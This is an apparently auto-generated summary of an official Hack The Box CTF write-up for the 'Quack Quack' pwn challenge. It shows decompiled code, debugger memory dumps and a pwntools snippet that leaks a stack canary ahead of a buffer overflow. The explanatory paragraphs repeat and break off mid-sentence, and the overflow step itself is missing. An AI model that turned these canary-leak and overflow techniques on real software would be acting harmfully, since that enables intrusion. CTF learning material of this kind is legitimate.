# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-602422021E3A7CC4`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: pwn/[Very Easy] Quack Quack/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Very%20Easy]%20Quack%20Quack/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Quack Quack ​ 4th May 2024 / Document No. D25.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Easy ​ Classification: Official

## Concept

Quack Quack ​ 4th May 2024 / Document No. D25.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Canaries, Buffer Overflow.

## Tools

python, gdb, checksec, dig

## Phases

### analysis: Disassembly

Starting with main(): As we can see, main only calls duckling(). Taking a look there. As we can see, there are 2 buffers, buf1[0x70] and buf2[] of unknown size so far. The juice of the challenge is these 2 lines: Our first input goes to buf1 and we get a leak of str_res[0x20]. That means we can leak up to 0x20 from the end of the buffer where the string Quack Quack is found in our input string. Luckily, we see that we can leak the canary address at such offset. After that, we can overflow the se

```c
00401605  int32_t main(int32_t argc, char** argv, char** envp)

00401611      void* fsbase
00401611      int64_t rax = *(fsbase + 0x28)
00401625      duckling()
00401633      *(fsbase + 0x28)
0040163c      if (rax == *(fsbase + 0x28))
00401644          return 0
0040163e      __stack_chk_fail()
0040163e      noreturn
```

**Expected:** we see that we can leak the canary address at such offset.

### analysis: Disassembly (command 2)

Starting with main(): As we can see, main only calls duckling(). Taking a look there. As we can see, there are 2 buffers, buf1[0x70] and buf2[] of unknown size so far. The juice of the challenge is these 2 lines: Our first input goes to buf1 and we get a leak of str_res[0x20]. That means we can leak up to 0x20 from the end of the buffer where the string Quack Quack is found in our input string. Luckily, we see that we can leak the canary address at such offset. After that, we can overflow the se

```c
004014a0  int64_t duckling()

004014a0  {
004014af      void* fsbase;
004014af      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
004014be      int64_t buf1;
004014be      __builtin_memset(&buf1, 0, 0x70);
0040153d      printf("Quack the Duck!\n\n> ");
0040154c      fflush(__TMC_END__);
00401562      read(0, &buf1, 0x66);
00401578      char* str_res = strstr(&buf1, "Quack Quack ");
0040158c      if (str_res == 0)
0040158c      {
00401598          error("Where are your Quack Manners?!\n");
004015a2          exit(0x520);
004015a2          /* no return */
0040158c      }
004015c4      printf("Quack Quack %s, ready to fight t…", &str_res[0x20]);
004015da      int64_t buf2;
004015da      read(0, &buf2, 0x6a);
004015e9      puts("Did you really expect to win a f…");
004015fc      if (canary == *(uint64_t*)((char*)fsbase + 0x28))
004015fc      {
00401604          return (canary - *(uint64_t*)((char*)fsbase + 0x28));
004015fc      }
004015fe      __stack_chk_fail();
004015fe      /* no return */
004014a0  }
```

**Expected:** we see that we can leak the canary address at such offset.

### analysis: Disassembly (command 3)

Starting with main(): As we can see, main only calls duckling(). Taking a look there. As we can see, there are 2 buffers, buf1[0x70] and buf2[] of unknown size so far. The juice of the challenge is these 2 lines: Our first input goes to buf1 and we get a leak of str_res[0x20]. That means we can leak up to 0x20 from the end of the buffer where the string Quack Quack is found in our input string. Luckily, we see that we can leak the canary address at such offset. After that, we can overflow the se

```c
char* str_res = strstr(&buf1, "Quack Quack ");
printf("Quack Quack %s, ready to fight t…", &str_res[0x20]);
```

**Expected:** we see that we can leak the canary address at such offset.

### analysis: Debugging

Now, to prove all this theory we can check the debugging. Running the program and adding 8 "A". After read, we see the status of $rsi. We see that the canary lies at 0x80 from the start of the buffer. As we can leak up to 0x20 bytes, we can find out that we leak the canary address (7 bytes and adding the last 0 due to read) at 0x71 bytes. After that, we need to calculate where we start to write our second input and check the canary and return address offsets. We see that the canary is at 0x58 by

```bash
pwndbg> x/20gx $rsi
0x7fffffffdd80:	0x4141414141414141	0x000000000000000a // 0x10
0x7fffffffdd90:	0x0000000000000000	0x0000000000000000 // 0x20
0x7fffffffdda0:	0x0000000000000000	0x0000000000000000 // 0x30
0x7fffffffddb0:	0x0000000000000000	0x0000000000000000 // 0x40
0x7fffffffddc0:	0x0000000000000000	0x0000000000000000 // 0x50
0x7fffffffddd0:	0x0000000000000000	0x0000000000000000 // 0x60
0x7fffffffdde0:	0x0000000000000000	0x0000000000000000 // 0x70
0x7fffffffddf0:	0x0000000000000000	0x5c9f27b935a3ab00 // 0x80
0x7fffffffde00:	0x00007fffffffde20	0x000000000040162a
0x7fffffffde10:	0x0000000000000000	0x5c9f27b935a3ab00
```

**Expected:** we see the status of $rsi.

### analysis: Debugging (command 2)

Now, to prove all this theory we can check the debugging. Running the program and adding 8 "A". After read, we see the status of $rsi. We see that the canary lies at 0x80 from the start of the buffer. As we can leak up to 0x20 bytes, we can find out that we leak the canary address (7 bytes and adding the last 0 due to read) at 0x71 bytes. After that, we need to calculate where we start to write our second input and check the canary and return address offsets. We see that the canary is at 0x58 by

```python
r.sendlineafter('> ', b'A'* (0x65 - len('Quack Quack ')) + b'Quack Quack ')

r.recvuntil('Quack Quack ')

canary = u64(r.recv(7).rjust(8, b'\x00'))
```

**Expected:** we see the status of $rsi.

### analysis: Debugging (command 3)

Now, to prove all this theory we can check the debugging. Running the program and adding 8 "A". After read, we see the status of $rsi. We see that the canary lies at 0x80 from the start of the buffer. As we can leak up to 0x20 bytes, we can find out that we leak the canary address (7 bytes and adding the last 0 due to read) at 0x71 bytes. After that, we need to calculate where we start to write our second input and check the canary and return address offsets. We see that the canary is at 0x58 by

```bash
pwndbg> x/20gx $rsi
0x7fffffffdda0:	0x0000000a42424242	0x0000000000000000 // 0x10
0x7fffffffddb0:	0x0000000000000000	0x0000000000000000 // 0x20
0x7fffffffddc0:	0x0000000000000000	0x0000000000000000 // 0x30
0x7fffffffddd0:	0x0000000000000000	0x0000000000000000 // 0x40
0x7fffffffdde0:	0x0000000000000000	0x0000000000000000 // 0x50
0x7fffffffddf0:	0x0000000000000000	0x4d559fb679f97c00 // 0x60
0x7fffffffde00:	0x00007fffffffde20	0x000000000040162a
0x7fffffffde10:	0x0000000000000000	0x4d559fb679f97c00
0x7fffffffde20:	0x0000000000000001	0x00007ffff7c29d90
0x7fffffffde30:	0x0000000000000000	0x0000000000401605
```

**Expected:** we see the status of $rsi.

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `pwn/[Very Easy] Quack Quack/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Very%20Easy]%20Quack%20Quack/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
